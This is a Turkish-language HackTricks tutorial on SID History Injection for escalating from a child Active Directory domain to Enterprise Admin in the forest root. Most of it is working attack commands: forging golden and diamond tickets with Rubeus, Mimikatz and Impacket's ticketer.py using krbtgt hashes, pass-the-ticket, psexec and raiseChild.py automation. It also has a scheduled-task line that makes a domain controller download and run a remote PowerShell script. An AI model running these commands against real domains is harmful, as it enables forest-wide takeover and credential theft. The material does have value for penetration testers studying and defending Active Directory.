# <span class="translation-source-anchor" id="sid-history-injection"></span>SID Geçmişi Enjeksiyonu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sid-history-injection-attack"></span>SID Geçmişi Enjeksiyon Saldırısı

**SID Geçmişi Enjeksiyon Saldırısı** , eski etki alanındaki kaynaklara erişimin devamını sağlarken **etki alanları arasında kullanıcı geçişine** yardımcı olmayı amaçlar. Bu, **kullanıcının önceki Güvenlik Tanımlayıcısının (SID) yeni hesabının SID Geçmişine eklenmesiyle** gerçekleştirilir. Özellikle bu süreç, üst etki alanındaki yüksek ayrıcalıklı bir grubun (ör. Enterprise Admins veya Domain Admins) SID'si SID Geçmişine eklenerek yetkisiz erişim sağlamak üzere manipüle edilebilir. Bu istismar, üst etki alanındaki tüm kaynaklara erişim sağlar.<sup>[[1]](#references)[[2]](#references)</sup>

Bu saldırıyı gerçekleştirmek için iki yöntem vardır: **Golden Ticket** veya **Diamond Ticket** oluşturmak.

**"Enterprise Admins"** grubunun SID'sini belirlemek için önce kök etki alanının SID'sini bulmak gerekir. SID belirlendikten sonra, kök etki alanının SID'sinin sonuna `-519` eklenerek Enterprise Admins grubunun SID'si oluşturulabilir. Örneğin, kök etki alanının SID'si `S-1-5-21-280534878-1496970234-700767426` ise, "Enterprise Admins" grubunun ortaya çıkan SID'si `S-1-5-21-280534878-1496970234-700767426-519` olur.<sup>[[1]](#references)</sup>

Sonu **512** ile biten **Domain Admins** gruplarını da kullanabilirsiniz.

Diğer etki alanındaki bir grubun (örneğin "Domain Admins") SID'sini bulmanın başka bir yolu da şudur:

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```


> [!WARNING]
> Bir güven ilişkisinde SID geçmişinin devre dışı bırakılabileceğini ve bunun bu saldırının başarısız olmasına yol açacağını unutmayın.

[**Belgelerde**](https://technet.microsoft.com/library/cc835085.aspx) belirtildiği gibi:<sup>[[3]](#references)</sup>
- netdom aracını kullanarak **orman güvenlerinde SIDHistory'yi devre dışı bırakma** (`netdom trust /domain: /EnableSIDHistory:no on the domain controller`)
- netdom aracını kullanarak **harici güvenlere SID Filtreleme Karantinası uygulama** (`netdom trust /domain: /quarantine:yes on the domain controller`)
- Tek bir orman içindeki etki alanı güvenlerine **SID Filtreleme uygulamak** , desteklenmeyen bir yapılandırma olduğundan ve işleyişi bozabilecek değişikliklere yol açabileceğinden önerilmez. Bir ormandaki bir etki alanı güvenilir değilse ormanın üyesi olmamalıdır. Bu durumda, SID Filtrelemenin ormanlar arası bir güven ilişkisine uygulanabilmesi için önce güvenilir ve güvenilmeyen etki alanlarını ayrı ormanlara ayırmak gerekir.

Bu yöntemi atlatma hakkında daha fazla bilgi için bu gönderiye bakın: [**https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4**](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="diamond-ticket-rubeus--krbtgt-aes256"></span>Elmas Bilet (Rubeus + KRBTGT-AES256)

Bunu en son denediğimde **`/ldap`** bağımsız değişkenini eklemem gerekti.

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap /ldap

# Or a ptt with a golden ticket
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
Rubeus.exe golden /rc4:<krbtgt hash> /domain:<child_domain> /sid:<child_domain_sid>  /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

#e.g.

execute-assembly ../SharpCollection/Rubeus.exe golden /user:Administrator /domain:current.domain.local /sid:S-1-21-19375142345-528315377-138571287 /rc4:12861032628c1c32c012836520fc7123 /sids:S-1-5-21-2318540928-39816350-2043127614-519 /ptt /ldap /nowrap /printcmd

# You can use "Administrator" as username or any other string
```

### <span class="translation-source-anchor" id="golden-ticket-mimikatz-with-krbtgt-aes256"></span>KRBTGT-AES256 ile Golden Ticket (Mimikatz)

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:<current_domain> /sid:<current_domain_sid> /sids:<victim_domain_sid_of_group> /aes256:<krbtgt_aes256> /startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:<HTML of krbtgt> instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

Golden Ticket'lar hakkında daha fazla bilgi için şuraya bakın:


{{#ref}}
golden-ticket.md
{{#endref}}


Elmas biletler hakkında daha fazla bilgi için:


{{#ref}}
diamond-ticket.md
{{#endref}}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

Ele geçirilmiş etki alanının KRBTGT karmasını kullanarak kök etki alanının DA'sına veya Kurumsal yöneticisine ayrıcalık yükseltin:

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

Saldırıdan elde edilen izinlerle yeni etki alanında, örneğin bir DCSync saldırısı gerçekleştirebilirsiniz:


{{#ref}}
dcsync.md
{{#endref}}

### <span class="translation-source-anchor" id="from-linux"></span>Linux'tan

#### <span class="translation-source-anchor" id="manual-with-ticketerpy"></span>[ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py) ile manuel

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep "Domain SID"
# Get root domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash <krbtgt_hash> -domain <child_domain> -domain-sid <child_domain_sid> -extra-sid <root_domain_sid> Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py <child_domain>/Administrator@dc.root.local -k -no-pass -target-ip 10.10.10.10
```

#### <span class="translation-source-anchor" id="automatic-using-raisechildpy"></span>[raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py) kullanarak otomatik

Bu, **alt etki alanından üst etki alanına ayrıcalık yükseltmeyi otomatikleştiren** bir Impacket betiğidir. Betiğin gereksinimleri:

- Hedef etki alanı denetleyicisi
- Alt etki alanında yönetici kullanıcısının kimlik bilgileri

İşleyiş şu şekildedir:

- Üst etki alanındaki Kurumsal Yöneticiler grubunun SID'sini alır
- Alt etki alanındaki KRBTGT hesabının karmasını alır
- Golden Ticket oluşturur
- Üst etki alanında oturum açar
- Üst etki alanındaki Administrator hesabının kimlik bilgilerini alır
- `target-exec` anahtarı belirtilirse Psexec üzerinden üst etki alanının Etki Alanı Denetleyicisi'nde kimlik doğrulaması yapar.

```bash
raiseChild.py -target-exec 10.10.10.10 <child_domain>/username
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Gizli Active Directory Kalıcılığı #14: SID Geçmişi - adsecurity.org](https://adsecurity.org/?p=1772)
- [2] [Güvenlik Tanımlayıcısı (SID) Nedir? - SentinelOne](https://www.sentinelone.com/blog/windows-sid-history-injection-exposure-blog/)
- [3] [Güven İlişkilerine Yönelik Güvenlik Hususları - Microsoft TechNet](https://technet.microsoft.com/library/cc835085.aspx)
- [4] [itm8.com - Etki Alanları Arasında Güvenlik Sınırı Olarak SID Filtreleme, Bölüm 4](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)

{{#include ../../banners/hacktricks-training.md}}

